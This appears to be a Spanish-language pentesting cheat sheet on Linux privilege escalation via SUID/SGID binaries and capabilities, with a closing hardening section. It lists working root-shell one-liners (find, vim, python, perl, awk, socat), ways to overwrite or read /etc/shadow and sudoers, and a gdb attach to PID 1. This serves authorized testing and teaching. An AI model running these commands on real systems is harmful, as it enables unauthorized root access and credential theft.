---
tags: [pentest, privesc, linux, suid, capabilities, gtfo]
---

# SUID / SGID / Capabilities

Técnicas clásicas de escalada local en **labs y scope autorizado**. Referencia rápida: [GTFOBins](https://gtfobins.github.io/).

## Detección

```sh
find / -perm -u=s -type f 2>/dev/null
find / -perm -g=s -type f 2>/dev/null
getcap -r / 2>/dev/null
stat -c '%a %U:%G %n' /bin/su /usr/bin/sudo /usr/bin/find
```

## Binarios SUID peligrosos (GTFOBins)

| Binario | Técnica (si tiene SUID) |
|---|---|
| `bash`, `sh`, `dash`, `zsh` | `bash -p` (conserva euid=0) |
| `find` | `find . -exec /bin/sh -p \; -quit` |
| `vim` / `vi` / `nvim` | `vim -c '!sh'` o `:set shell=/bin/sh` → `:!sh` |
| `less` / `more` / `man` | abrir archivo → `!/bin/sh` |
| `nano` | `^R^X` → `reset; sh 1>&0 2>&0` |
| `python` / `python3` | `python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'` |
| `perl` / `ruby` / `php` | `perl -e '$(=$<; exec "/bin/sh";'` / `php -r 'posix_setuid(0); system("/bin/sh");'` |
| `awk` | `awk 'BEGIN{system("/bin/sh")}'` |
| `curl` / `wget` | descargar y sobrescribir archivo root (o `--output` sobre `/etc/shadow`) |
| `cp` / `mv` | sobrescribir `/etc/sudoers` o `/etc/shadow` con archivo propio |
| `nmap` (< 7.0) | `nmap --interactive` → `!sh` |
| `pkexec` (CVE-2021-4034 "PwnKit") | vulnerable en polkit < 0.105-26 / 0.117-2 (parcheado) |
| `mount` / `umount` | montar disco / manipular `fstab` |
| `socat` | `socat EXEC:/bin/sh,setuid=0,setgid=0 ...` |

## Ejemplos concretos

```sh
# find SUID
find / -name 'x' -exec /bin/sh -p \; -quit

# vim SUID
/usr/bin/vim -c ':!sh'

# python SUID
/usr/bin/python3 -c 'import os; os.seteuid(0); os.execv("/bin/sh", ["sh"])'

# bash SUID (el -p mantiene eff uid)
/bin/bash -p
```

## SGID

Ejecuta con el **GID del grupo dueño**. Útil para leer archivos restringidos por grupo o escribir en directorios de ese grupo:

```sh
find / -perm -g=s -type f 2>/dev/null
# Ejemplo típico: /usr/bin/wall o /usr/bin/write SGID tty → interactuar con terminales de otros usuarios
```

## Linux Capabilities

En vez de SUID completo, el kernel concede privilegios concretos:

```sh
getcap -r / 2>/dev/null
# Capabilities peligrosas:
# cap_setuid=ep   → cambiar UID a 0 (python, perl, php, vim, ruby, tar, gdb)
# cap_setgid=ep   → cambiar GID
# cap_dac_override=ep → leer/escribir cualquier archivo (sin respetar permisos)
# cap_dac_read_search=ep → leer cualquier archivo (ej. /etc/shadow)
# cap_sys_admin=ep  → casi root (montar, ptrace, etc.)
# cap_sys_ptrace=ep → inyectar en procesos root (gdb,enser)
```

Ejemplos:

```sh
# python3 con cap_setuid=ep
/usr/bin/python3.11 -c 'import os; os.setuid(0); os.system("/bin/sh")'

# perl con cap_setuid=ep
/usr/bin/perl -e '$( = $<; exec "/bin/sh";'

# tar con cap_dac_override=ep → leer /etc/shadow
/usr/bin/tar -cf /tmp/shadow.tar /etc/shadow

# gdb con cap_sys_ptrace=ep → attach a proceso root
gdb -p 1
```

Comprobar capabilities de un binario:

```sh
getcap /usr/bin/python3.11
setcap -r /usr/bin/python3.11     # quitar (defensa)
```

## Defensa / detección (Blue Team)

```bash
# Auditoría periódica
find / -perm -4000 -type f -ls 2>/dev/null > /tmp/suid-baseline.txt
diff /tmp/suid-baseline.txt <(find / -perm -4000 -type f -ls 2>/dev/null)
getcap -r / 2>/dev/null > /tmp/caps-baseline.txt
# Hardening
chmod u-s /usr/bin/innecesario
setcap -r /usr/bin/python3.11
mount -o nosuid /tmp /home /var/tmp      # en /etc/fstab
# Monitoreo: eventos de auditoría (auditd) sobre ejecución de SUID nuevos
```

Ver [[07-PRIVESC-LINUX/Linux Enumeration Commands|Enumeration Commands]] y [[07-PRIVESC-LINUX/Sudo Misconfigurations|Sudo Misconfigurations]].
